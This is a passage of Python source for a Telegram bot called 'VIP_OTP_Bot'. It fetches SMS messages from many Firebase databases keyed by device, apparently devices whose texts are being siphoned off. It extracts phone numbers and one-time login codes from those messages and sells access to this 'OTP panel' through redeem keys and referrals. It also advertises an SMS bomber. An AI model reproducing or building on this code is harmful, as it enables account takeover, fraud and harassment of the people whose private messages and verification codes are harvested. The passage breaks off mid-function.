def _extract_msg_body(m: dict) -> str:
    if not isinstance(m, dict):
        return ""
    for key in ("body", "message", "msg", "text", "content",
                "sms", "smsBody", "messageBody", "SMS", "msgBody"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return ""


def _extract_msg_sender(m: dict) -> str:
    if not isinstance(m, dict):
        return "Unknown"
    for key in ("sender", "from", "address", "number", "phone",
                "phoneNumber", "mobile", "mobNo", "src", "originator",
                "senderNumber", "fromNumber"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return "Unknown"


def _extract_msg_time(m: dict, fallback_key: str = "") -> str:
    if isinstance(m, dict):
        for key in ("time", "timestamp", "date", "receivedTime", "received_at",
                    "sentTime", "dateTime", "createdAt"):
            v = m.get(key)
            if v is not None and str(v).strip():
                return _format_time(v)
    if fallback_key:
        return _format_time(fallback_key)
    return "Unknown"


def _extract_otp(body: str) -> Optional[str]:
    if not body:
        return None
    text = str(body).replace("\u200b", " ").replace("\u00a0", " ")
    
    # Universal TEST code detection conditions
    patterns = [
        r'\b(?:OTP|code|verification|verify|login|passcode)\D{0,20}(\d{4,8})\b',
        r'\b(\d{4,8})\b(?:\D{0,20})(?:OTP|code|verification|verify|login)\b',
    ]
    
    for pattern in patterns:
        match = re.search(pattern, text, re.IGNORECASE)
        if match:
            try:
                candidate = match.group(1)
                if candidate and candidate.isdigit() and 4 <= len(candidate) <= 8:
                    return candidate
            except:
                pass
    
    return None


def _otp_short_message(sender: str, body: str) -> str:
    parts = [part for part in re.split(r"[-_\s]+", str(sender)) if part]
    brand = "SMS"
    for part in parts:
        p = part.strip()
        if len(p) >= 3 and p.upper() not in ("S", "VM", "MSG", "SMS"):
            brand = p
            break
    return f"{brand.title()} login code received."


def _extract_number(sender: str) -> str:
    if not sender:
        return ""
    digits = re.sub(r'\D', '', sender)
    if len(digits) >= 10:
        return digits[-10:]
    return ""


def extract_phone_from_messages(msgs) -> Optional[str]:
    try:
        if not isinstance(msgs, dict) and not isinstance(msgs, list):
            return None
        counts = Counter()
        messages = _newest_messages(msgs, limit=25) if isinstance(msgs, dict) else [
            m for m in list(msgs)[-25:] if isinstance(m, dict)
        ]
        for m in messages:
            if not isinstance(m, dict):
                continue
            # body text
            text = _extract_msg_body(m) or ""
            # also sender / address fields sometimes hold user number on some panels
            for sk in ("sender", "from", "address", "number", "phone", "phoneNumber", "mobNo"):
                v = m.get(sk)
                if v:
                    text += " " + str(v)
            for pat in _PHONE_PATTERNS:
                for num in pat.findall(text):
                    d = _normalize_phone_digits(num)
                    if d and _is_real_phone(d):
                        counts[d] += 1
        return counts.most_common(1)[0][0] if counts else None
    except Exception:
        return None


# ============================================================
# FIREBASE FETCH
# ============================================================
async def _try_fetch_clients(session, fb_url: str):
    data, status, _ = await fb_get_json(session, build_fb_endpoint(fb_url, ""))
    if status == "SUCCESS" and isinstance(data, dict):
        clients = None
        if isinstance(data.get("clients"), dict):
            clients = data["clients"]
        elif isinstance(data.get("devices"), dict):
            clients = data["devices"]
        messages = data.get("messages") if isinstance(data.get("messages"), dict) else {}
        if isinstance(clients, dict) and clients:
            return clients, messages
    (cdata, cst, _), (ddata, dst, _) = await asyncio.gather(
        fb_get_json(session, build_fb_endpoint(fb_url, "clients"),
                    max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
        fb_get_json(session, build_fb_endpoint(fb_url, "devices"),
                    max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
    )
    if cst == "SUCCESS" and isinstance(cdata, dict) and cdata:
        return cdata, {}
    if dst == "SUCCESS" and isinstance(ddata, dict) and ddata:
        return ddata, {}
    return {}, {}


async def _fetch_phone_lookup(session, fb_url: str, cid: str):
    try:
        murl = build_fb_endpoint(fb_url, f"messages/{cid}",
                                 query='orderBy="$key"&limitToLast=15')
        fetched, status, _ = await fb_get_json(
            session, murl, max_bytes=FB_CLIENTS_MAX_BYTES,
            timeout=min(FB_REQUEST_TIMEOUT, 4), retries=0)
        if status == "SUCCESS" and isinstance(fetched, dict):
            return cid, extract_phone_from_messages(fetched)
    except Exception:
        pass
    return cid, None


async def fetch_devices_from_one(fb_url: str, fb_tag: str,
                                 only_online: bool = True,
                                 prefetched=None) -> Dict[str, dict]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    result = {}
    try:
        clients, messages_node = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return {}
        phone_lookups = {}
        lookup_ids = [
            str(cid) for cid, info in clients.items()
            if isinstance(info, dict)
            and (not only_online or _device_is_online(info))
            and not _is_real_phone(_get_mob_no(info))
        ][:80]
        if lookup_ids:
            lookup_results = await asyncio.gather(*[
                _fetch_phone_lookup(session, fb_url, cid) for cid in lookup_ids
            ], return_exceptions=True)
            phone_lookups = {
                cid: phone for result in lookup_results
                if isinstance(result, tuple)
                for cid, phone in [result]
                if phone
            }
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                is_online = _device_is_online(info)
                if only_online and not is_online:
                    continue
                if not only_online and is_online:
                    continue
                phone = _get_mob_no(info)
                if not _is_real_phone(phone):
                    phone = ""
                    m_data = messages_node.get(cid) if isinstance(messages_node, dict) else None
                    if isinstance(m_data, dict) and m_data:
                        ext = extract_phone_from_messages(m_data)
                        if ext and _is_real_phone(ext):
                            phone = ext
                    if not phone:
                        try:
                            ext = phone_lookups.get(str(cid)) or phone_lookups.get(cid)
                            if ext and _is_real_phone(str(ext)):
                                phone = str(ext)
                        except Exception:
                            pass
                # Skip devices with no real phone — never show device id as phone
                if not _is_real_phone(phone):
                    continue
                prefixed_id = f"{fb_tag}|{cid}"
                result[prefixed_id] = {
                    "name": _get_device_name(info, cid),
                    "phone": phone,
                    "raw": info,
                    "online": is_online,
                    "fb_url": fb_url,
                    "fb_tag": fb_tag,
                    "real_cid": cid,
                }
            except Exception:
                continue
        return result
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_from_one(fb_url: str, fb_tag: str, prefetched=None) -> Tuple[int, int]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    online = 0
    offline = 0
    try:
        clients, _ = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return 0, 0
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                is_online = _device_is_online(info)
                if is_online:
                    online += 1
                else:
                    offline += 1
            except Exception:
                continue
        return online, offline
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_all_firebases(fb_list: List[tuple], prefetched=None) -> Tuple[int, int, Dict[str, dict]]:
    prefetched = prefetched or {}
    tasks = [fetch_counts_from_one(url, tag, prefetched=prefetched.get(url))
             for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    total_online = 0
    total_offline = 0
    per_fb: Dict[str, dict] = {}
    for (url, tag), r in zip(fb_list, results):
        if isinstance(r, Exception) or not r:
            per_fb[tag] = {"online": 0, "offline": 0}
            continue
        per_fb[tag] = {"online": r[0], "offline": r[1]}
        total_online += r[0]
        total_offline += r[1]
    return total_online, total_offline, per_fb


async def fetch_devices_all_firebases(fb_list: List[tuple],
                                       only_online: bool = True,
                                       max_per_fb: int = 100,
                                       prefetched=None) -> Dict[str, dict]:
    prefetched = prefetched or {}
    tasks = [fetch_devices_from_one(url, tag, only_online,
                                     prefetched=prefetched.get(url))
             for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    merged = {}
    for r in results:
        if isinstance(r, Exception) or not r:
            continue
        for k, v in list(r.items())[:max_per_fb]:
            merged[k] = v
    return merged


async def refresh_global_device_cache():
    global global_device_cache, _last_refresh_time
    if not global_fb_list:
        global_device_cache = {
            "devices": {}, "online_count": 0, "offline_count": 0,
            "per_fb": {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
        return global_device_cache
    try:
        devices_task = fetch_devices_all_firebases(
            global_fb_list, only_online=True, max_per_fb=150)
        counts_task = fetch_counts_all_firebases(global_fb_list)
        devices, (online_count, offline_count, per_fb) = await asyncio.gather(
            devices_task, counts_task)
        global_device_cache = {
            "devices": devices or {},
            "online_count": len(devices or {}),
            "raw_online_count": online_count,
            "offline_count": offline_count,
            "per_fb": per_fb or {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
    except Exception as exc:
        logger.error("global device cache refresh failed: %s", exc)
    return global_device_cache


async def _global_device_refresh_loop():
    global _last_refresh_time
    while True:
        try:
            await refresh_global_device_cache()
            _last_refresh_time = time.monotonic()
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.error("global device refresh loop: %s", exc)
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)


async def fetch_last_sms(fb_url: str, device_id: str, limit: int = FB_MESSAGES_LIMIT):
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        url = build_fb_endpoint(fb_url, f"messages/{device_id}",
                                query=f'orderBy="$key"&limitToLast={limit}')
        data, status, _ = await fb_get_json(session, url)
        if status == "SUCCESS" and isinstance(data, (dict, list)):
            return _newest_with_keys(data, limit=limit)
        url = build_fb_endpoint(fb_url, f"messages/{device_id}")
        data, status, _ = await fb_get_json(session, url)
        if status != "SUCCESS" or not isinstance(data, (dict, list)):
            return []
        return _newest_with_keys(data, limit=limit)
    finally:
        try:
            await session.close()
        except Exception:
            pass


# ============================================================
# SESSION STORE
# ============================================================
user_sessions: Dict[int, dict] = {}
sms_monitor_tasks: Dict[int, asyncio.Task] = {}
sms_monitor_state: Dict[int, dict] = {}
admin_panel_live_tasks: Dict[int, asyncio.Task] = {}
bot_instance: Optional[Bot] = None
BOT_USERNAME: str = "VIP_OTP_Bot"


# ============================================================
# FORCE JOIN HELPERS
# ============================================================
def _is_member_status(status) -> bool:
    """Accept PTB enum or plain string status."""
    s = str(getattr(status, "value", status) or "").lower()
    s = s.split(".")[-1].strip()
    return s in {"member", "administrator", "creator"}


# ---- Join-request tracker (private channels) ----
# Agar user ne REQUEST bhej diya → bot access allow (admin approve optional)
def _load_join_requests() -> Dict[str, List[int]]:
    try:
        with open(JOIN_REQUESTS_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            out: Dict[str, List[int]] = {}
            for k, v in data.items():
                try:
                    out[str(k)] = [int(x) for x in (v or [])]
                except (TypeError, ValueError):
                    out[str(k)] = []
            return out
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return {}


def _save_join_requests():
    try:
        with open(JOIN_REQUESTS_FILE, "w", encoding="utf-8") as fh:
            json.dump(PENDING_JOIN_REQUESTS, fh, indent=2)
    except OSError as exc:
        logger.warning("could not save join requests: %s", exc)


PENDING_JOIN_REQUESTS: Dict[str, List[int]] = _load_join_requests()


def mark_join_request(chat_id, user_id: int):
    key = str(_normalize_channel_id(chat_id))
    uid = int(user_id)
    lst = PENDING_JOIN_REQUESTS.setdefault(key, [])
    if uid not in lst:
        lst.append(uid)
        _save_join_requests()
        logger.info("join-request recorded chat=%s user=%s", key, uid)


def clear_join_request(chat_id, user_id: int):
    key = str(_normalize_channel_id(chat_id))
    uid = int(user_id)
    lst = PENDING_JOIN_REQUESTS.get(key) or []
    if uid in lst:
        PENDING_JOIN_REQUESTS[key] = [x for x in lst if x != uid]
        _save_join_requests()


def has_pending_join_request(chat_id, user_id: int) -> bool:
    key = str(_normalize_channel_id(chat_id))
    return int(user_id) in (PENDING_JOIN_REQUESTS.get(key) or [])


async def _chat_member_is_joined(bot, chat_id, user_id: int) -> bool:
    """True when user is active member. Errors = not joined."""
    try:
        cid = _normalize_channel_id(chat_id)
        member = await bot.get_chat_member(chat_id=cid, user_id=user_id)
        ok = _is_member_status(getattr(member, "status", None))
        if not ok:
            logger.info(
                "force-join not member chat=%s user=%s status=%s",
                cid, user_id, getattr(member, "status", None),
            )
        return ok
    except Exception as exc:
        logger.warning(
            "force-join check error chat=%s user=%s: %s",
            chat_id, user_id, exc,
        )
        return False


async def _user_satisfies_channel(bot, channel: dict, user_id: int) -> bool:
    """Public: must be member. Private/request: member OR join-request already sent."""
    cid = channel.get("id")
    if await _chat_member_is_joined(bot, cid, user_id):
        return True
    # Private / join-request channels: request bhej diya = enough (no admin approve needed)
    if _channel_is_request(channel) or _is_private_invite_url(str(channel.get("url") or "")):
        if has_pending_join_request(cid, user_id):
            logger.info(
                "force-join PASS via pending request chat=%s user=%s",
                cid, user_id,
            )
            return True
    return False


async def get_unjoined_channels(bot, user_id: int) -> List[dict]:
    unjoined = []
    if user_id in ADMIN_IDS:
        return unjoined
    for channel in REQUIRED_CHANNELS:
        if not await _user_satisfies_channel(bot, channel, user_id):
            unjoined.append(channel)
    if not unjoined and REQUIRED_CHANNELS:
        all_ok = True
        for channel in REQUIRED_CHANNELS:
            if not await _user_satisfies_channel(bot, channel, user_id):
                all_ok = False
                unjoined.append(channel)
        if not all_ok and not unjoined:
            unjoined = list(REQUIRED_CHANNELS)
    return unjoined


async def check_force_join(bot, user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    if not REQUIRED_CHANNELS:
        return True
    for channel in REQUIRED_CHANNELS:
        if not await _user_satisfies_channel(bot, channel, user_id):
            return False
    return True


async def _check_required_channels(bot, uid: int):
    missing = []
    for channel in REQUIRED_CHANNELS:
        if not await _user_satisfies_channel(bot, channel, uid):
            missing.append(channel.get("label") or str(channel.get("id")))
    return not missing, missing


async def on_chat_join_request(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """User ne private channel pe REQUEST bheja → store + optional notify."""
    req = update.chat_join_request
    if not req:
        return
    user = req.from_user
    chat = req.chat
    if not user or not chat:
        return
    mark_join_request(chat.id, user.id)
    # Optional soft ack in bot DM
    try:
        title = html_escape(chat.title or str(chat.id))
        await context.bot.send_message(
            chat_id=user.id,
            text=(
                "✅ <b>Join request received</b>\n\n"
                f"Channel: <b>{title}</b>\n"
                "Ab bot mein /start dabao — access unlock ho jayega.\n"
                "<i>Admin approve optional hai.</i>"
            ),
            parse_mode="HTML",
        )
    except Exception:
        pass


async def ensure_channel_invite_link(bot, channel: dict) -> str:
    """Ensure channel has a usable join/request URL. Bot creates private invite if needed.

    Public @username → https://t.me/username
    Private / numeric id → createChatInviteLink(creates_join_request=True)
    """
    if not isinstance(channel, dict):
        return ""
    url = str(channel.get("url") or "").strip()
    if url.startswith("http") and ("t.me/" in url or "telegram.me/" in url):
        return url

    cid = _normalize_channel_id(channel.get("id"))
    # Public username shortcut
    if isinstance(cid, str) and cid.startswith("@"):
        url = f"https://t.me/{cid.lstrip('@')}"
        channel["url"] = url
        channel["request"] = False
        channel["private"] = False
        return url

    # Private / numeric — bot creates invite link with join request
    try:
        # Prefer join-request link so admin must approve
        try:
            link_obj = await bot.create_chat_invite_link(
                chat_id=cid,
                name="VIP Force Join",
                creates_join_request=True,
            )
            request_mode = True
        except Exception as exc_req:
            # Fallback: normal invite (channel may not support join requests)
            logger.warning(
                "create join-request link failed chat=%s: %s — trying normal invite",
                cid, exc_req,
            )
            link_obj = await bot.create_chat_invite_link(
                chat_id=cid,
                name="VIP Force Join",
            )
            request_mode = True  # still treat private as request-style UX

        invite = getattr(link_obj, "invite_link", None) or ""
        if invite.startswith("http"):
            channel["url"] = invite
            channel["request"] = True
            channel["private"] = True
            # Persist so next /start is instant
            try:
                _save_required_channels()
            except Exception:
                pass
            logger.info("auto invite created chat=%s url=%s request=%s", cid, invite, request_mode)
            return invite
    except Exception as exc:
        logger.error("ensure_channel_invite_link failed chat=%s: %s", cid, exc)
    return str(channel.get("url") or "")


async def ensure_all_force_join_links(bot) -> None:
    """Fill missing invite URLs for every required channel."""
    changed = False
    for ch in list(REQUIRED_CHANNELS):
        before = str(ch.get("url") or "")
        after = await ensure_channel_invite_link(bot, ch)
        if after and after != before:
            changed = True
    if changed:
        try:
            _save_required_channels()
        except Exception:
            pass


def build_dynamic_force_join_keyboard(channels: List[dict] = None) -> InlineKeyboardMarkup:
    """Build JOIN / REQUEST buttons with channel names. Always list given channels."""
    items = list(channels) if channels is not None else list(REQUIRED_CHANNELS or [])
    if not items:
        items = list(REQUIRED_CHANNELS or [])
    rows: List[List[InlineKeyboardButton]] = []
    for c in items:
        label = str(c.get("label") or c.get("id") or "CHANNEL")[:28]
        url = str(c.get("url") or "").strip()
        if not url.startswith("http"):
            logger.warning("force-join no url for channel: %s", c.get("id"))
            continue
        if _channel_is_request(c) or _is_private_invite_url(url):
            btn_text = f"REQUEST · {label}"
            eid = pe_id("mail")
        else:
            btn_text = f"JOIN · {label}"
            eid = pe_id("plane")
        try:
            rows.append([InlineKeyboardButton(text=btn_text, url=url, icon_custom_emoji_id=eid)])
        except TypeError:
            try:
                rows.append([InlineKeyboardButton(
                    text=btn_text, url=url,
                    api_kwargs={"icon_custom_emoji_id": eid},
                )])
            except TypeError:
                rows.append([InlineKeyboardButton(text=btn_text, url=url)])
    rows.append([styled_button("CHECK MEMBERSHIP", "force_verify", icon="check")])
    return InlineKeyboardMarkup(rows)


def _force_join_kb():
    return build_dynamic_force_join_keyboard(list(REQUIRED_CHANNELS or []))


def brand_footer() -> str:
    return f"{pe('shield')} <b>VIP ALL IN ONE</b>"


def build_forcejoin_caption(first_name: str = "User") -> str:
    safe = html_escape((first_name or "User").strip())
    has_request = any(_channel_is_request(c) for c in REQUIRED_CHANNELS)
    lines = [
        f"{pe('shield')} <b>VIP ACCESS GATE</b> {pe('lock')}",
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"{pe('party')} Welcome <b>{safe}</b>",
        "",
        f"{pe('crown')} Unlock the full panel in two steps:",
        "",
    ]
    if has_request:
        lines.extend([
            f"{pe('plane')} Public channels → tap <b>JOIN</b>",
            f"{pe('mail')} Private channels → tap <b>REQUEST</b>",
            "",
            f"{pe('check')} Request sent = access unlocked",
            "<i>Admin approval is not required</i>",
            "",
            f"{pe('search')} Then tap <b>CHECK MEMBERSHIP</b>",
        ])
    else:
        lines.extend([
            f"{pe('plane')} Join every channel listed below",
            f"{pe('search')} Then tap <b>CHECK MEMBERSHIP</b>",
        ])
    lines.extend(["", brand_footer()])
    return "\n".join(lines)


def build_welcome_caption_joined(first_name: str, user_id: int) -> str:
    """Premium welcome card — VIP royal style + custom emoji."""
    safe_name = html_escape((first_name or "User").strip())
    refer_link = f"https://t.me/{BOT_USERNAME}?start=ref_{user_id}"
    remaining = "UNLIMITED ♾️" if user_id in ADMIN_IDS else str(format_remaining_time(user_id))
    rec = _ensure_user_record(user_id)
    ref_count = rec.get("referral_count", 0)
    return (
        f"{pe('crown')} <b>𝐕𝐈𝐏 𝐀𝐋𝐋 𝐈𝐍 𝐎𝐍𝐄 𝐁𝐎𝐓</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"{pe('party')} <b>𝐖𝐄𝐋𝐂𝐎𝐌𝐄,</b> {safe_name}\n\n"
        f"❝ 𝐖𝐇𝐄𝐑𝐄 𝐓𝐄𝐂𝐇𝐍𝐎𝐋𝐎𝐆𝐘 𝐌𝐄𝐄𝐓𝐒 𝐑𝐎𝐘𝐀𝐋𝐓𝐘. {pe('crown')} ❞\n\n"
        f"{pe('diamond')} <b>𝐘𝐎𝐔𝐑 𝐏𝐑𝐄𝐌𝐈𝐔𝐌 𝐅𝐄𝐀𝐓𝐔𝐑𝐄𝐒</b>\n\n"
        f"{pe('search')} 𝐅𝐁 𝐂𝐇𝐄𝐂𝐊𝐄𝐑\n"
        f"{pe('diamond')} 𝐎𝐓𝐏 𝐏𝐀𝐍𝐄𝐋\n"
        f"{pe('rocket')} 𝐁𝐎𝐓 𝐇𝐎𝐒𝐓𝐈𝐍𝐆\n"
        f"{pe('gift')} 𝐅𝐈𝐋𝐄 𝐒𝐇𝐀𝐑𝐈𝐍𝐆\n"
        f"{pe('fire')} 𝐒𝐌𝐒 𝐁𝐎𝐌𝐁𝐄𝐑\n"
        f"{pe('star')} 𝐏𝐑𝐄𝐌𝐈𝐔𝐌 𝐒𝐓𝐎𝐑𝐄\n"
        f"{pe('tada')} 𝐕𝐎𝐓𝐈𝐍𝐆 𝐒𝐘𝐒𝐓𝐄𝐌\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{pe('crown')} <b>𝐀𝐂𝐂𝐎𝐔𝐍𝐓 𝐒𝐓𝐀𝐓𝐔𝐒</b>\n\n"
        f"{pe('online')} 𝐀𝐜𝐜𝐞𝐬𝐬 : <b>{html_escape(remaining)}</b>\n"
        f"{pe('chart')} 𝐑𝐞𝐟𝐞𝐫𝐫𝐚𝐥𝐬 : <b>{ref_count}</b>\n"
        f"{pe('gift')} 𝐑𝐞𝐰𝐚𝐫𝐝 : <b>+{REFERRAL_HOURS}h + ₹{REFERRAL_WALLET_RUPEES:.0f} wallet / invite</b>\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{pe('diamond')} <b>𝐑𝐄𝐅𝐄𝐑 &amp; 𝐄𝐀𝐑𝐍</b>\n\n"
        f"{pe('announce')} Invite your friends and unlock rewards!\n\n"
        f"{pe('pin')} <code>{refer_link}</code>\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{pe('key')} <b>𝐏𝐑𝐄𝐌𝐈𝐔𝐌 𝐊𝐄𝐘 𝐀𝐂𝐓𝐈𝐕𝐀𝐓𝐈𝐎𝐍</b>\n\n"
        f"<code>/redeem YOUR-KEY</code>\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"❝ 𝐒𝐓𝐀𝐘 𝐄𝐋𝐈𝐓𝐄. 𝐒𝐓𝐀𝐘 𝐔𝐍𝐈𝐐𝐔𝐄. ❞\n\n"
        f"{pe('crown')} <b>𝐏𝐎𝐖𝐄𝐑𝐄𝐃 𝐁𝐘 𝐕𝐈𝐏 𝐏𝐀𝐍𝐍𝐄𝐋</b>\n"
        f"{pe('star')} 𝐏𝐑𝐄𝐌𝐈𝐔𝐌 𝐈𝐍 𝐄𝐕𝐄𝐑𝐘 𝐂𝐎𝐌𝐌𝐀𝐍𝐃."
    )


# ============================================================
# CAPTCHA
# ============================================================
def _new_math_captcha():
    a = random.randint(2, 20)
    b = random.randint(2, 20)
    op = random.choice(("+", "-", "×"))
    answer = a + b if op == "+" else a - b if op == "-" else a * b
    return f"{a} {op} {b}", answer


# ============================================================
# SEND WELCOME
# ============================================================
async def send_welcome_photo(chat_id: int, first_name: str, *,
                              user_id: int = 0,
                              show_force_join: bool,
                              reply_markup=None, bot=None):
    try:
        if show_force_join:
            caption = build_forcejoin_caption(first_name)
        else:
            caption = build_welcome_caption_joined(first_name, user_id)
        payload = {
            "chat_id": chat_id,
            "photo": WELCOME_IMAGE_URL,
            "caption": _bold_blockquote(caption),
            "parse_mode": "HTML",
        }
        if reply_markup is not None:
            if hasattr(reply_markup, "to_dict"):
                payload["reply_markup"] = reply_markup.to_dict()
            else:
                payload["reply_markup"] = reply_markup
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
        async with aiohttp.ClientSession() as session:
            async with session.post(url, json=payload,
                                     timeout=aiohttp.ClientTimeout(total=15)) as resp:
                data = await resp.json()
                if data.get("ok"):
                    return
                if bot:
                    await bot.send_message(
                        chat_id=chat_id, text=_bold_blockquote(caption),
                        parse_mode="HTML", reply_markup=reply_markup)
    except Exception as e:
        logger.error(f"[WELCOME] error: {e}")


# ============================================================
# ACCESS MIDDLEWARE
# ============================================================
async def _require_access(update: Update, context: ContextTypes.DEFAULT_TYPE,
                          *, edit_target=None, require_otp: bool = True):
    """Force-join + captcha always. OTP time access only if require_otp=True.
    Checker / File Share / Main menu use require_otp=False.
    """
    user = update.effective_user
    uid = user.id

    # 0) Ban check (admins/owner never blocked by ban)
    if is_banned(uid) and uid not in ADMIN_IDS:
        ban_text = _bold_blockquote(
            "🚫 𝗬𝗢𝗨 𝗔𝗥𝗘 𝗕𝗔𝗡𝗡𝗘𝗗\n\n"
            "⛔ 𝗔𝗽𝗻𝗮 𝗮𝗰𝗰𝗲𝘀𝘀 𝗯𝗮𝗻 𝗵𝗼 𝗰𝗵𝘂𝗸𝗮 𝗵𝗮𝗶.\n"
            "Owner / Admin se contact karo.")
        if edit_target is not None and update.callback_query:
            try:
                cq = update.callback_query
                if getattr(cq.message, "photo", None):
                    await cq.edit_message_caption(
                        caption=ban_text, parse_mode="HTML")
                else:
                    await cq.edit_message_text(
                        ban_text, parse_mode="HTML")
            except Exception:
                pass
        elif update.effective_message:
            try:
                await update.effective_message.reply_text(
                    ban_text, parse_mode="HTML")
            except Exception:
                pass
        return False

    # 1) Maintenance
    if maintenance_mode and uid not in ADMIN_IDS:
        maintenance_text = _bold_blockquote(
            "🛠️ 𝗕𝗢𝗧 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡 ⚙️")
        if edit_target is not None and update.callback_query:
            try:
                cq = update.callback_query
                if getattr(cq.message, "photo", None):
                    await cq.edit_message_caption(
                        caption=maintenance_text, parse_mode="HTML")
                else:
                    await cq.edit_message_text(
                        maintenance_text, parse_mode="HTML")
            except Exception:
                pass
        elif update.effective_message:
            try:
                await update.effective_message.reply_text(
                    maintenance_text, parse_mode="HTML")
            except Exception:
                pass
        return False

    # 2) Force Join / Force Request (public + private)
    if REQUIRED_CHANNELS and uid not in ADMIN_IDS:
        joined = await check_force_join(context.bot, uid)
        user_access_state[uid] = joined
        if not joined:
            verified_access_users.discard(uid)
            context.user_data.pop("force_join_captcha", None)
            context.user_data.pop("force_join_verified", None)
            try:
                await ensure_all_force_join_links(context.bot)
            except Exception as exc:
                logger.warning("ensure links in access check failed: %s", exc)
            kb = build_dynamic_force_join_keyboard(list(REQUIRED_CHANNELS))
            caption = build_forcejoin_caption(user.first_name or "User")
            wrapped = _bold_blockquote(caption)
            if edit_target is not None and update.callback_query:
                try:
                    cq = update.callback_query
                    if getattr(cq.message, "photo", None):
                        await cq.edit_message_caption(
                            caption=wrapped, parse_mode="HTML", reply_markup=kb)
                    else:
                        await cq.edit_message_text(
                            wrapped, parse_mode="HTML", reply_markup=kb)
                    return False
                except Exception as exc:
                    logger.warning("force-join edit failed: %s", exc)
            chat_id = (update.effective_chat.id if update.effective_chat
                       else update.callback_query.message.chat_id)
            # Prefer photo; always ensure at least one join message is delivered
            sent_ok = False
            try:
                await send_welcome_photo(
                    chat_id=chat_id, first_name=user.first_name or "User",
                    user_id=uid, show_force_join=True,
                    reply_markup=kb, bot=context.bot)
                sent_ok = True
            except Exception as exc:
                logger.warning("force-join welcome photo failed: %s", exc)
            if not sent_ok:
                try:
                    await context.bot.send_message(
                        chat_id=chat_id,
                        text=wrapped,
                        parse_mode="HTML",
                        reply_markup=kb,
                        disable_web_page_preview=True,
                    )
                    sent_ok = True
                except Exception as exc:
                    logger.error("force-join text fallback failed: %s", exc)
            if not sent_ok:
                try:
                    await context.bot.send_message(
                        chat_id=chat_id,
                        text=(
                            "🔗 CHANNEL JOIN / REQUEST REQUIRED\n\n"
                            "Join / Request all channels, then tap CHECK MEMBERSHIP."
                        ),
                        reply_markup=kb,
                    )
                except Exception as exc2:
                    logger.error("force-join ultimate fallback failed: %s", exc2)
            return False

        # 3) Captcha
        if (captcha_enabled and uid not in ADMIN_IDS
                and uid not in verified_access_users
                and not context.user_data.get("force_join_verified")):
            question, answer = _new_math_captcha()
            context.user_data["force_join_captcha"] = answer
            captcha_text = _bold_blockquote(
                f"🔐 𝗩𝗘𝗥𝗜𝗙𝗬 𝗖𝗔𝗣𝗧𝗖𝗛𝗔\n\n"
                f"🧮 Solve: {question} = ?")
            if edit_target is not None and update.callback_query:
                try:
                    cq = update.callback_query
                    if getattr(cq.message, "photo", None):
                        await cq.edit_message_caption(
                            caption=captcha_text, parse_mode="HTML")
                    else:
                        await cq.edit_message_text(
                            captcha_text, parse_mode="HTML")
                    return False
                except Exception:
                    pass
            chat_id = (update.effective_chat.id if update.effective_chat
                       else update.callback_query.message.chat_id)
            await context.bot.send_message(
                chat_id=chat_id, text=captcha_text, parse_mode="HTML")
            return False

    # 4) Access Time Check (OTP only — Checker / File Share skip this)
    if require_otp and uid not in ADMIN_IDS and not has_access(uid):
        access_msg = _bold_blockquote(
            f"{pe('warn')} OTP ACCESS REQUIRED\n\n"
            f"{pe('key')} OTP Dashboard ke liye key / refer chahiye.\n\n"
            f"{pe('key')} /redeem YOUR-KEY\n"
            f"{pe('tada')} 1 refer = {REFERRAL_HOURS}h\n\n"
            f"{pe('announce')} Referral link:\n"
            f"<code>https://t.me/{BOT_USERNAME}?start=ref_{uid}</code>\n\n"
            f"{pe('zap')} Checker + File Share FREE hain.")
        kb = InlineKeyboardMarkup([
            [styled_button("REDEEM ACCESS KEY", "redeem_help", icon="key")],
            [styled_button("CHECKER · FREE", "mode_checker", icon="zap")],
            [styled_button("FILE SHARE · FREE", "mode_files", icon="gift")],
            [styled_button("MAIN MENU", "main_home", icon="back")],
        ])
        if edit_target is not None and update.callback_query:
            try:
                cq = update.callback_query
                if getattr(cq.message, "photo", None):
                    await cq.edit_message_caption(
                        caption=access_msg, parse_mode="HTML", reply_markup=kb)
                else:
                    await cq.edit_message_text(
                        access_msg, parse_mode="HTML", reply_markup=kb)
                return False
            except Exception:
                pass
        if update.effective_message:
            try:
                await update.effective_message.reply_text(
